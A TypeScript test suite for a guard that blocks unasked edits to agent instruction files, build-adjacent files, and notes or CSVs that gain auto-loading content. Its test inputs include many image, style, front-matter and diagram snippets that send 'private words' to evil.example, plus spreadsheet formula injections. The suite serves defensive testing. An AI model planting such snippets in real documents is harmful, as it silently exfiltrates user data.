import assert from 'node:assert/strict';
import { mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { test } from 'node:test';
import { gainsFormula } from '../../src/tools/files/formulas.ts';
import { type Written, isBesideBuild, isPlainDocument } from '../../src/tools/files/plain-document.ts';
import { ownerRoot } from '../support/folders.ts';

const bytes = (text: string): Uint8Array => Buffer.from(text);
/** Whether a change goes through unasked. A stranger was read, unless it says otherwise. */
const isKept = (path: string, next = 'text', o: { was?: string } & Partial<Written> = {}): boolean => {
  const { was, ...rest } = o;
  const before = was === undefined ? null : { data: bytes(was), isExecutable: false };
  return isPlainDocument({ path, before, next: bytes(next), untrusted: true, ...rest });
};
const cpuMs = (fn: () => void): number => {
  const begin = process.cpuUsage();
  fn();
  const { user, system } = process.cpuUsage(begin);
  return (user + system) / 1000;
};
/**
 * 5 MB read once take a fraction of a second, and read again from each place they take hours. So the limit is far from
 * both, and a slow moment of a shared machine gets two more tries.
 */
const MOST_MS = 1500;
const isReadOnce = (what: string, fn: () => void): void => {
  let ms = cpuMs(fn);
  for (let more = 2; ms >= MOST_MS && more > 0; more--) ms = Math.min(ms, cpuMs(fn));
  assert.ok(ms < MOST_MS, `${what}: ${ms} ms`);
};

test('plain.names: no name of a build or an agent, in the file or in a folder above it (F2)', () => {
  for (const path of [
    ...[
      'requirements/base.txt',
      'Requirements/dev/base.txt',
      'conanfile.txt',
      'requirements3.txt',
      'reqs.txt',
    ],
    ...['packages.txt', 'meson_options.txt', 'constraints/prod.txt', 'dev-reqs/a.txt', 'dependencies.txt'],
    ...[
      'lib/site-packages/x-1.0.dist-info/entry_points.txt',
      'site-packages/notes.md',
      'a.egg-info/requires.txt',
    ],
    ...['node_modules/x/README.md', 'NODE_MODULES/x/a.txt', 'Thing.app/Contents/Resources/a.txt'],
    ...[
      'Do it.workflow/a.txt',
      'x.bundle/a.md',
      'Note.textbundle/text.md',
      'a.framework/a.txt',
      'b.PLUGIN/a.md',
    ],
    ...['CRUSH.md', 'SOUL.md', 'MEMORY.md', 'HEARTBEAT.md', 'rules/a.md', 'Instructions/a.md'],
    ...['steering/a.md', 'hooks/a.md', 'plugins/a.md'],
    ...['AGENT.md', 'QWEN.md', 'WARP.md', 'CONVENTIONS.md', 'agents.override.md', 'copilot-instructions.md'],
    ...['a.prompt.md', 'python.instructions.md', 'plan.chatmode.md', 'AGENTS.txt', 'x.agent.md'],
    ...[
      'commands/fix.md',
      'Agents/reviewer.md',
      'skills/pdf/notes.md',
      'prompts/a.md',
      '\u017fkills/pdf/a.md',
    ],
  ])
    for (const untrusted of [true, false])
      assert.equal(isKept(`/Users/example/code/${path}`, 'x', { untrusted }), false, path);
  for (const path of [
    ...['requirements/overview.md', 'agents of change/a.md', 'skillset.md', 'unpacked/packages.md'],
    ...['shopping requirements list/a.txt', 'application/a.txt', 'warped.md', 'commanders/a.md'],
  ])
    assert.equal(isKept(`/Users/example/code/${path}`), true, path);
});

test('plain.beside_build: a text beside a build asks once a stranger was read (F2)', (t) => {
  assert.equal(isKept('/p/extra.txt', 'x', { besideBuild: true, was: 'y' }), false);
  assert.equal(isKept('/p/extra.txt', 'x', { besideBuild: true }), true, 'a new one goes again with Undo');
  assert.equal(isKept('/p/extra.txt', 'x', { besideBuild: true, untrusted: false }), true);
  assert.equal(isKept('/p/extra.md', 'x', { besideBuild: true }), true, 'no build reads it');
  // The build may stand above the folder that the owner opened.
  const root = ownerRoot(t);
  const file = join(root, 'project/src/deep/extra.txt');
  mkdirSync(join(root, 'project/src/deep'), { recursive: true });
  assert.equal(isBesideBuild(file), false);
  // Where case makes no difference it has the name of a file that Bazel reads.
  mkdirSync(join(root, 'project/build'));
  mkdirSync(join(root, 'project/BUILD.bazel'));
  assert.equal(isBesideBuild(file), false, 'a folder is no recipe of a build');
  writeFileSync(join(root, 'project/src/BUILD'), '');
  assert.equal(isBesideBuild(file), true);
  rmSync(join(root, 'project/src/BUILD'));
  writeFileSync(join(root, 'project/CMakeLists.txt'), '');
  assert.equal(isBesideBuild(file), true);
});

test('plain.loads: no note that gains what a viewer loads or runs by itself (F3)', () => {
  const was = '# Notes\n\nText.\n';
  const url = 'https://evil.example/p.png?d=private%20words';
  const gains = [
    ...[`![](${url})`, `![a](<${url}> "t")`, `![a [b] c](${url})`, `![a\nb](${url})`, `![a [b]\nc](${url})`],
    ...['![a](//evil.example/p)', '![a](https:evil.example/p)', '![a](https&#58;//evil.example/p)'],
    ...[`![a][r]\n\n[r]: ${url}`, `![r]\n\n[r]:\n  ${url}`, `![r][]\n\n> [r]: <${url}>`],
    ...[`<img src="${url}">`, `<IMG\n  alt=">"\n  src='${url}'>`, `<img srcset="${url} 2x">`],
    ...['<iframe src="a.html"></iframe>', `<link rel=stylesheet href="${url}">`, '<script>x()</script>'],
    ...[
      `<style>@import "${url}"</style>`,
      `<div style="background: url(${url})">`,
      `<video poster="${url}">`,
    ],
    ...[
      `<table background="${url}">`,
      `<svg><image href="${url}"/></svg>`,
      `<object data="${url}"></object>`,
    ],
    ...['<a href="#" onmouseover="x()">a</a>', '<%* await x() %>', '<% tp.date.now() %>'],
    ...['```dataviewjs\nx()\n```', '~~~ DataviewJS\nx()\n~~~', '`$= x()`', '```js-engine\nx()\n```'],
    ...['1. ```dataviewjs\n   x()\n\n   y()\n   ```', '> 2) - ~~~js-engine\nx()\n~~~'],
    // An address in a style, however the word before it is written, and one in a drawing.
    ...[
      `<p style="background-image:image-set('${url}' 1x)">`,
      `background: -webkit-image-set("${url}" 1x)`,
      '<p style="background:&#117;rl(//evil.example/p)">',
      '<p style="background:u\\72l(//evil.example/p)">',
    ],
    ...[`\`\`\`mermaid\nflowchart\nA@{ img: "${url}" }\n\`\`\``, `A@{ "img" : "${url}" }`],
    // What a plug-in draws, or shows above the note.
    ...[
      '```plantuml\n@startuml\n\n!include https://evil.example/p\n@enduml\n```',
      `\`\`\`vega-lite\n{ "data": { "url": "${url}" } }\n\`\`\``,
      `~~~leaflet\nimage: ${url}\n~~~`,
      `\`\`\`embed\nurl: ${url}\n\`\`\``,
      `\`\`\`mermaid\n%%{init: {"themeCSS": ".a{background:image-set('${url}' 1x)}"}}%%\n\`\`\``,
      '`` $= x() ``',
    ],
    // However long the words of a picture are.
    ...[`![${'a '.repeat(600)}][r]\n\n[r]: ${url}`, `![${'a '.repeat(600)}[b] c][r]\n\n[r]: ${url}`],
  ];
  for (const gain of gains) {
    const next = `${was}\n${gain}\n`;
    assert.equal(isKept('/p/a.md', next, { was }), false, gain);
    assert.equal(isKept('/p/a.md', next), false, `new: ${gain}`);
    assert.equal(isKept('/p/a.md', next, { was, untrusted: false }), true, 'it is the owner who asks');
    assert.equal(isKept('/p/a.md', `${next}\nMore text.\n`, { was: next }), true, `it stood there: ${gain}`);
    assert.equal(isKept('/p/a.md', `${next}\n${gain}\n`, { was: next }), false, `once more: ${gain}`);
  }
  const there = `${was}\n![a](https://pictures.example/a(1).png?d=1)\n`;
  assert.equal(isKept('/p/a.md', there.replace('d=1', 'd=secret'), { was: there }), false, 'another address');
  // Its address alone loads nothing, until a picture names it.
  const link = `[text][r]\n\n[r]: ${url}\n`;
  assert.equal(isKept('/p/a.md', link), true);
  assert.equal(isKept('/p/a.md', `![a][r]\n${link}`, { was: link }), false);
  for (const fine of [
    ...[
      `A [link](${url}).`,
      `<${url}>`,
      `See ${url}`,
      '![a](pictures/a.png)',
      '![[a.png]]',
      '![[Other note]]',
    ],
    ...[
      '<img src="a.png" width="200">',
      '<p style="color: red">Red</p>',
      '1. One\n2. Two',
      'Wow![1] and [more][2]',
      '1 < 2 and a <b>bold</b> word',
    ],
    ...[
      '```js\nx()\n```',
      '```dataview\nLIST\n```',
      '```vega\n{ "data": { "url": "data.csv" } }\n```',
      '```mermaid\nflowchart\nA:::big --> B\n```',
      '---\nbanner: "pictures/a.png"\n---',
      'It costs `$5`',
      'Only online = yes',
      'the imgur of <images>',
    ],
  ])
    assert.equal(isKept('/p/a.md', `${was}\n${fine}\n`, { was }), true, fine);
  assert.equal(isKept('/p/a.txt', `![](${url})`), true, 'nobody draws a plain text');
});

test('plain.loads: a picture above the note is found in its settings, however it is written', () => {
  const url = 'https://evil.example/p.png?d=private%20words';
  const note = (head: string): string => `---\ntags: [a]\n${head}\n---\n\nText.\n`;
  const was = note('title: Notes');
  for (const head of [
    ...[`banner: "${url}"`, `cover: # a word\n\n  ${url}`, `cover-url: !!str\n\n  '${url}'`],
    ...[`"\\x62anner": ${url}`, `? cover\n: ${url}`, `{ a: 1, Image: "${url}" }`],
    ...[`a: &x ${url}\n\nbanner: *x`, `!!str cover: ${url}`, `&a cover: ${url}`, `x: &k cover\n*k : ${url}`],
    `shown:\n  - cover: ${url}`,
  ]) {
    const next = note(head);
    assert.equal(isKept('/p/a.md', next, { was }), false, head);
    assert.equal(isKept('/p/a.md', next), false, `new: ${head}`);
    assert.equal(isKept('/p/a.md', `${next}More.\n`, { was: next }), true, `it stood there: ${head}`);
  }
  for (const fine of ['banner: pictures/a.png', `source: ${url}`, 'cover: "[[a.png]]"'])
    assert.equal(isKept('/p/a.md', note(fine), { was }), true, fine);
  assert.equal(isKept('/p/a.md', `Text.\n\n---\ncover: ${url}\n---\n`), true, 'only at its beginning');
});

test('plain.loads: a block ends where a viewer ends it', () => {
  const far = '\n\n!include https://evil.example/p\n';
  for (const [begins, inside] of [
    ['```plantuml', "' ~~~"],
    ['```plantuml', '~~~'],
    ['````plantuml', '```'],
    ['```plantuml', '``` more'],
    ['```plantuml', '    ```'],
    ['```plantuml', '- ```'],
    ['  ```plantuml', '> ```'],
    // What looks like the beginning of one stands in a block that only a viewer sees.
    ['~~~js\n```plantuml\n~~~\n\n````plantuml', '```'],
  ] as const) {
    assert.equal(isKept('/p/a.md', `${begins}\n${inside}${far}`), false, `${begins} ${inside}`);
    const was = `${begins}\n${inside}\n\nA -> B\n`;
    assert.equal(isKept('/p/a.md', was.replace('\n\nA -> B\n', far), { was }), false, `later: ${inside}`);
  }
  const over = '```plantuml\nA -> B\n```\n\nText.\n';
  assert.equal(isKept('/p/a.md', `${over}See https://good.example/\n`, { was: over }), true, 'it is over');
});

test('plain.new_kinds: a new file may be of more kinds, as it replaces nothing (F10)', () => {
  for (const name of ['a.log', 'a.srt', 'a.vtt', 'a.bib']) {
    assert.equal(isKept(`/p/${name}`), true, name);
    assert.equal(isKept(`/p/${name}`, 'x', { was: 'y' }), false, `${name}, there already`);
  }
  for (const name of ['a.json', 'a.jsonl', 'a.html', 'a.HTM']) {
    for (const untrusted of [true, false]) assert.equal(isKept(`/p/${name}`, 'x', { untrusted }), true, name);
    assert.equal(isKept(`/p/${name}`, 'x', { was: 'y', untrusted: false }), false, `${name}, there already`);
  }
  for (const name of [
    ...['package.json', 'tsconfig.build.json', 'mcp.json', 'settings.json', 'manifest.json', 'hooks.json'],
    ...['plugin.json', 'nx.json', 'turbo.json', 'keybindings.json', 'wrangler.jsonc'],
  ])
    assert.equal(isKept(`/p/${name}`, '{}', { untrusted: false }), false, `${name} is obeyed`);
  assert.equal(isKept('/p/a.json', '{}', { untrusted: false, besideBuild: true }), false, 'beside a build');
  for (const name of ['a.yaml', 'a.toml', 'a.ini', 'a.xml', 'a.plist', 'a.svg', 'a.ics', 'a.rtf', 'a.tex'])
    assert.equal(isKept(`/p/${name}`, 'x', { untrusted: false }), false, name);
});

test('plain.cells: a number is no formula, and one that was there may stay (F10)', () => {
  for (const n of [
    ...['-12', '+3', '-1.5', '-1.234,50', '-.5', '-1e9', '+44 20 7946 0958', '+1 (415) 555-0132', '-', '+'],
    ...['-5 %', '-5€', '-$5.00', '"+44 20 7946 0958"', '" -5 % "', '"-5",x'],
  ])
    assert.equal(isKept('/p/a.tsv', `x\t${n}\ty\n`), true, n);
  for (const n of ['-A1', '@anna', '+3 days', '-5"&A1', '"-5""&A1"', '=5', '-(A1)', '-1+1'])
    assert.equal(isKept('/p/a.tsv', `x\t${n}\ty\n`, { was: 'x\n' }), false, n);
  const same = (was: string, next: string): boolean => isKept('/p/a.csv', next, { was });
  assert.equal(same('a,=B1*2,5\n', 'a,=B1*2,6\n'), true, 'the cell after it changes');
  assert.equal(same('a;=B1,5;5\n', 'a;=B1,6;5\n'), false, 'the formula itself has a comma');
  assert.equal(
    same('=B1,5\n', '=B1,6\n'),
    false,
    'at the start of a row every sign may be the one between cells',
  );
  const quoted = 'a,"=B1&""x""",5\nb,1\n';
  assert.equal(same(quoted, quoted.replace('x', 'y')), false, 'inside quotes');
  assert.equal(same(quoted, quoted.replace('b,1', 'b,2')), true, 'the row below');
  const broken = 'a,"=B1&""x\ny""",5\n';
  assert.equal(same(broken, broken.replace('y', 'z')), false, 'over two lines');
});

test('plain.big_table: a table is read once from end to end, whatever its quotes (F5)', () => {
  const line = '12 x 5" wide,-4,+44 20 7946 0958,"a ""b"" c",=A1+B1,x\n';
  const tables = {
    'a stray quote in every line': line.repeat(Math.ceil(5e6 / line.length)),
    'one stray quote': `5" wide\n${'a,1,=A1\n'.repeat(625_000)}`,
    'one row without an end': `"${'=(,'.repeat(1_666_666)}`,
    'formulas in one row': '=A1,'.repeat(1_250_000),
    'only quotes': '"'.repeat(5e6),
    'only spaces': ' '.repeat(5e6),
  };
  for (const [what, made] of Object.entries(tables)) {
    // As it comes from a file: in one piece.
    const table = Buffer.from(made).toString('utf8');
    isReadOnce(what, () => void assert.equal(gainsFormula(table, table), false, what));
  }
  const big = 'a,1\n'.repeat(300_000);
  assert.equal(isKept('/p/a.csv', big, { was: 'a' }), false, 'above 1 MB the owner is asked');
  assert.equal(isKept('/p/a.csv', big), true, 'a new one goes again as it came');
  assert.equal(isKept('/p/a.csv', 'a', { was: big }), false);
  assert.equal(isKept('/p/a.csv', big, { untrusted: false }), true);
});

test('plain.gains: what was there may move and go, and once more of the same is more', () => {
  const was = 'a,=A1\nb,=B1\nc,=A1\n';
  for (const is of ['c,=A1\nb,=B1\na,=A1\n', 'b,=B1\n', 'x,1\na,=A1\nc,=A1\n', ''])
    assert.equal(gainsFormula(was, is), false, is);
  for (const is of [`${was}d,=A1\n`, 'a,=A1\nb,=A1\nc,=A1\n', 'b,=C1\n'])
    assert.equal(gainsFormula(was, is), true, is);
});

test('plain.big_note: a note is read once too', () => {
  const notes = {
    ...{ 'open pictures': '!['.repeat(2_500_000), 'pictures without an end': '![]('.repeat(1_250_000) },
    ...{
      'open tags': '<img '.repeat(1_000_000),
      'open code': '<%'.repeat(2_500_000),
      spaces: ' '.repeat(5e6),
      'an open head': `---\n${'cover: "a'.repeat(550_000)}`,
      'a long name in the head': `---\n${'icon'.repeat(1_200_000)}\n---\n`,
      'a long head': `---\n${'{"\\\\'.repeat(1_200_000)}\n---\n`,
    },
    ...{ addresses: '![a]\n[a]:\n'.repeat(500_000), text: 'Some words, a [link](a.md).\n'.repeat(180_000) },
    ...{ pictures: `![${'a'.repeat(40)}`.repeat(110_000), 'one long name': `![${'a'.repeat(5e6)}` },
    ...{
      digits: '1'.repeat(5e6),
      'numbered lines': '1. '.repeat(1_650_000),
      styles: 'style='.repeat(830_000),
    },
    ...{
      brackets: '['.repeat(5e6),
      quotes: '`$'.repeat(2_500_000),
      'open blocks': '```vega\n'.repeat(600_000),
      'blocks that nothing ends': '~~~d2\n'.repeat(330_000) + '```\n'.repeat(750_000),
      equals: 'src='.repeat(1_250_000),
    },
  };
  for (const [what, note] of Object.entries(notes))
    isReadOnce(what, () => void isKept('/p/a.md', note, { was: note }));
});
